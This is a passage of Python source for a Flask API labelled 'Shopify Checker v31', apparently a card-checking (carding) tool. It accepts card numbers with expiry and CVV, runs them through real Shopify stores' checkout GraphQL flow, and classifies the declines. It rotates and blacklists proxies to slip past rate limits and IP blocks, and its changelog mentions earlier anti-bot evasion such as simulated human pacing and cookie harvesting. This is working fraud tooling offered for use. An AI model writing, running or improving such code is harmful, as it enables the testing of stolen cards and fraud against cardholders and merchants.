                    raw_code = err.get("code", "") or "PAYMENT_FAILED"
                    msg = (err.get("messageUntranslated") or err.get("message") or "")
                    if isinstance(msg, dict): msg = json.dumps(msg)
                    print(f"[poll] FailedReceipt code={raw_code} msg={str(msg)[:120]}")
                    if "minimum payment amount" in str(msg).lower():
                        return False, "BELOW_MERCHANT_MINIMUM", gateway, report_total, currency
                    if raw_code == "PAYMENTS_INSUFFICIENT_FUNDS":
                        raw_code = "INSUFFICIENT_FUNDS"
                    if raw_code == "CAPTCHA_REQUIRED":
                        # Payment processor returned a decline code of
                        # CAPTCHA_REQUIRED — this is a payment decline, NOT a
                        # bot-detection wall.  The card was submitted and
                        # processed successfully but the payment was rejected.
                        raw_code = "CARD_DECLINED"
                    return False, raw_code, gateway, report_total, currency
                if tn == "ActionRequiredReceipt":
                    return False, "3DS_REQUIRED", gateway, report_total, currency
                if tn in ("ProcessingReceipt", "WaitingReceipt"):
                    continue

                # No valid receipt type — then check for GraphQL errors
                if "errors" in pj:
                    real_err = extract_real_error_from_text(final_text)
                    if not real_err:
                        for err in (pj.get("errors") or []):
                            if isinstance(err, dict):
                                code = (err.get("extensions") or {}).get("code") or ""
                                msg = err.get("message", "")
                                if isinstance(msg, dict): msg = json.dumps(msg)
                                if code and msg:
                                    real_err = f"{code}: {msg}"
                                elif msg and ("declined" in msg.lower() or "card" in msg.lower()):
                                    real_err = msg[:120]
                                elif code:
                                    real_err = code
                    print(f"[poll] ⚠️ raw error resp: {final_text[:500]}")
                    # Only treat as CAPTCHA if there's no receipt data at all
                    if is_captcha_required(final_text) and not rd:
                        return False, "CARD_DECLINED", gateway, report_total, currency
                    return False, real_err or "Poll GraphQL error", gateway, report_total, currency

            return True, "ORDER_SUBMITTED_POLL_TIMEOUT", gateway, report_total, currency

    except Exception as e:
        err_str = str(e)
        print(f"{tag} EXC {type(e).__name__}: {err_str[:200]}")
        if _looks_like_connection_error(err_str):
            return False, "Change Proxy", gateway, variant_price_fallback, currency
        if not any(x in err_str.lower() for x in
                   ("clientresponseerror", "contenten", "brotli", "timeout")):
            traceback.print_exc()
        return False, f"Error Processing Card: {err_str[:120]}", \
               gateway, variant_price_fallback, currency


app = Flask(__name__)


def _pretty(data, status=200):
    return app.response_class(
        response=json.dumps(data, indent=2, ensure_ascii=False),
        status=status, mimetype="application/json")


def parse_cc_string(cc_string):
    parts = cc_string.split("|")
    if len(parts) != 4:
        raise ValueError("Invalid CC format. Use: CC|MM|YYYY|CVV")
    cc, mes, ano, cvv = [p.strip() for p in parts]
    if len(ano) == 2: ano = "20" + ano
    return cc, mes, ano, cvv


@app.route("/shopify", methods=["GET"])
@app.route("/shopii", methods=["GET"])
def shopify_checker():
    start = time.time()
    try:
        site = request.args.get("site")
        cc_string = request.args.get("cc")
        proxy_str = request.args.get("proxy")
        variant_id = request.args.get("variant")
        _force_country = request.args.get("country")
        if variant_id and variant_id.strip().lower() in ("none", "null", "0", ""):
            variant_id = None

        if not site:
            return _pretty({"error": "Missing 'site'", "Status": False}, 400)
        if not cc_string:
            return _pretty({"error": "Missing 'cc'", "Status": False}, 400)
        try:
            cc, mes, ano, cvv = parse_cc_string(cc_string)
        except ValueError as e:
            return _pretty({"error": str(e), "Status": False}, 400)

        print(f"\n[REQ] 🚀 site={site} cc={cc[:6]}*** proxy={bool(proxy_str)} variant={variant_id}")

        # Per-proxy key: serialize checks that share the same proxy IP so a
        # single IP never exceeds Shopify's rate limit. Distinct proxies run
        # in parallel. Direct (no proxy) checks share one key ("__direct__").
        _pkey = (proxy_str.strip() if (proxy_str and proxy_str.strip()) else "__direct__")

        # If this proxy IP is currently blacklisted (throttled recently),
        # fail fast → the bot rotates to a fresh IP.
        if _proxy_is_dead(_pkey):
            elapsed = time.time() - start
            return _pretty({
                "Gateway": "UNKNOWN", "Price": 0.0, "Currency": "USD",
                "PriceUSD": 0.0, "FXRate": 1.0, "FXLive": True,
                "Response": "Change Proxy (cooling down)", "Status": False,
                "cc": cc_string, "Time": f"{elapsed:.2f}s",
            })

        # NOTE: per-proxy semaphore REMOVED — it deadlocked when a hung
        # process_card never released it (threads piled up holding the lock →
        # 0/452 forever). We now rely on the GLOBAL cap + a hard task cancel.
        loop = asyncio.new_event_loop()
        try:
            _CHECK_SEMAPHORE.acquire()
            try:
                _CARD_HARD_TIMEOUT = float(os.environ.get("CARD_HARD_TIMEOUT", "110"))
                async def _run_with_zone_retry():
                    # Try the cheapest variant; if it can't be CHECKED OUT
                    # (delivery unavailable — e.g. a shipping-protection add-on
                    # or a domestic-only item), exclude it and move to the NEXT
                    # cheapest until one reaches a real card verdict.
                    _tried = set()
                    res = await process_card(cc, mes, ano, cvv, site, variant_id,
                                             proxy_str, force_country=_force_country,
                                             exclude_vids=_tried)
                    for _vt in range(4):
                        _rmsg = str(res[1] or "").upper()
                        _zone_fail = (not res[0]) and any(k in _rmsg for k in (
                                "DELIVERY_ZONE", "ZONE_NOT_FOUND", "NO_DELIVERY_ZONE",
                                "DELIVERY_UNAVAILABLE", "TOTAL_NOT_RESOLVED",
                                "UNAVAILABLETERMS", "NO DELIVERY"))
                        if not _zone_fail or variant_id:
                            # If a specific variant was requested, or not a
                            # delivery failure, try locale-country once then stop.
                            if _zone_fail and _force_country != "LOCALE":
                                print("[zone-retry] 🔁 delivery miss — retrying store locale country")
                                res = await process_card(cc, mes, ano, cvv, site, variant_id,
                                                         proxy_str, force_country="LOCALE",
                                                         exclude_vids=_tried)
                                continue
                            break
                        # process_card already added the variant it used to the
                        # `_tried` set; re-pick excluding it.
                        print(f"[variant-retry] ♻️ delivery unavailable — skipping to next cheapest "
                              f"(tried {len(_tried)})")
                        res = await process_card(cc, mes, ano, cvv, site, None, proxy_str,
                                                 force_country=_force_country, exclude_vids=_tried)
                    return res
                _task = loop.create_task(_run_with_zone_retry())
                # Hard wall-clock cancel — fires even if process_card stops
                # yielding (blocking curl call), because call_later runs the
                # cancel on the loop's own timer.
                loop.call_later(_CARD_HARD_TIMEOUT, _task.cancel)
                try:
                    success, message, gateway, price, currency = loop.run_until_complete(_task)
                except (asyncio.CancelledError, asyncio.TimeoutError):
                    success, message, gateway, price, currency = (
                        False, "Change Proxy (timeout)", "UNKNOWN", 0.0, "USD")
                _u = str(message or "").upper()
                # Only blacklist a proxy on a GENUINE connection/proxy failure.
                # Store-side WAF ("Failed to get checkout URL / session token")
                # is NOT the proxy dying — blacklisting it there caused a
                # cascade where a working proxy got cooled 180s and every
                # later card returned "Change Proxy (cooling down)".
                if (not success) and any(k in _u for k in (
                    "CHANGE PROXY", "IP BLOCKED", "SERVER DISCONNECT",
                )):
                    _proxy_mark_dead(_pkey)
            finally:
                _CHECK_SEMAPHORE.release()
        finally:
            try:
                # cancel any lingering tasks then close
                for _t in asyncio.all_tasks(loop):
                    _t.cancel()
                loop.run_until_complete(asyncio.sleep(0))
            except Exception:
                pass
            loop.close()

        elapsed = time.time() - start
        clean = extract_clean_response(message)
        if not success:
            print(f"[REQ] ❌ RAW: {str(message)[:400]}")
        try: pf = float(str(price).replace(",", ""))
        except (ValueError, TypeError): pf = 0.0
        price_usd, fx_rate, fx_live = to_usd(pf, currency)
        print(f"[REQ] 🏁 {elapsed:.2f}s | {clean} | {pf} {currency} (~${price_usd} USD) | status={success}")
        return _pretty({
            "Gateway": gateway, "Price": pf, "Currency": currency,
            "PriceUSD": price_usd, "FXRate": fx_rate, "FXLive": fx_live,
            "Response": clean, "Status": success,
            "cc": cc_string, "Time": f"{elapsed:.2f}s",
        })
    except Exception as e:
        elapsed = time.time() - start
        return _pretty({
            "error": str(e), "Status": False, "Gateway": "UNKNOWN",
            "Price": 0.0, "Currency": "USD", "Response": f"ERROR: {str(e)}",
            "cc": request.args.get("cc", ""), "Time": f"{elapsed:.2f}s",
        }, 500)


@app.route("/ids", methods=["GET"])
def ids_endpoint():
    cache = {bid: dict(v) for bid, v in _ID_CACHE.items()}
    return _pretty({
        "hardcoded": {
            "Proposal": PERSISTED_ID_PROPOSAL,
            "SubmitForCompletion": PERSISTED_ID_SUBMIT,
            "PollForReceipt": PERSISTED_ID_POLL,
        },
        "pci_build_id": PCI_BUILD_ID,
        "cache_by_build_id": cache,
        "cache_size": len(cache),
        "cache_max": _ID_CACHE._max,
        "raw_queries_available": _RAW_QUERIES_AVAILABLE,
        "uvloop": "active" if "uvloop" in sys.modules else "inactive",
    })


@app.route("/health", methods=["GET"])
def health():
    return _pretty({
        "status": "ok",
        "raw_queries_available": _RAW_QUERIES_AVAILABLE,
        "tier3_enabled": _RAW_QUERIES_AVAILABLE,
        "uvloop": "active" if "uvloop" in sys.modules else "inactive",
    })


@app.route("/", methods=["GET"])
def index():
    return _pretty({
        "name": "Shopify Checker v31 — {any:True} tax fix + compressed pacing",
        "endpoints": {
            "checker": "/shopii?site=URL&cc=CC|MM|YYYY|CVV&proxy=PROXY[&variant=ID]",
            "ids": "/ids",
            "health": "/health",
        },
        "changes_vs_v30": [
            "taxes.proposedTotalAmount → {any:True} (both Proposal + Submit)",
            "taxes.proposedTotalIncludedAmount → {any:True} (both Proposal + Submit)",
            "merchandise.expectedTotalPrice → {any:True} (both Proposal + Submit)",
            "Removed all tax/merch/subtotal/shipping extraction from _extract_amounts_from_seller",
            "Removed subtotal extraction from checkout HTML",
            "Removed amount_str_tax / amount_str_merch / tax_amount / merch_line_total / shipping_amount variables",
            "Fixed TAX_TAX_INCLUSIVITY_MISMATCH on VAT-inclusive (UK/EU) stores",
            "Removed all human-like pacing (_pace_skewed, _human_jitter, _human_scroll)",
            "Removed cookie fetchers (_harvest_analytics_cookies, _warm_checkout_session)",
            "Removed unnecessary fetchers (_deep_browse, _fetch_checkout_assets)",
            "Fixed currency mismatch: address country now follows store currency, never overrides it",
        ],
    })


if __name__ == "__main__":
    if sys.platform == "win32":
        asyncio.set_event_loop_policy(asyncio.WindowsSelectorEventLoopPolicy())

    import logging
    logging.getLogger("werkzeug").setLevel(logging.ERROR)

    port = int(os.environ.get("PORT", 5000))
    host = os.environ.get("HOST", "0.0.0.0")

    uv_status = "active" if "uvloop" in sys.modules else "inactive"
    print("=" * 70)
    print(f"  Shopify Checker v31 — {host}:{port}")
    print(f"  Raw queries:  {'ENABLED' if _RAW_QUERIES_AVAILABLE else 'DISABLED'} (Tier-3 fallback)")
    print(f"  Tax mode:     {{any:True}} (Shopify computes VAT/tax from payment amount)")
    print(f"  Analytics:    disabled (removed cookie fetchers)")
    print(f"  Assets:       disabled (removed asset prefetch)")
    print(f"  Pacing:       none (fast mode)")
    print(f"  uvloop:       {uv_status}")
    print(f"  PCI build:    {PCI_BUILD_ID}")
    print("=" * 70)

    try:
        app.run(host=host, port=port, debug=False, threaded=True, use_reloader=False)
    except OSError as e:
        if "Address already in use" in str(e):
            print(f"\n[FATAL] Port {port} occupied — fuser -k {port}/tcp")
            sys.exit(1)
        raise
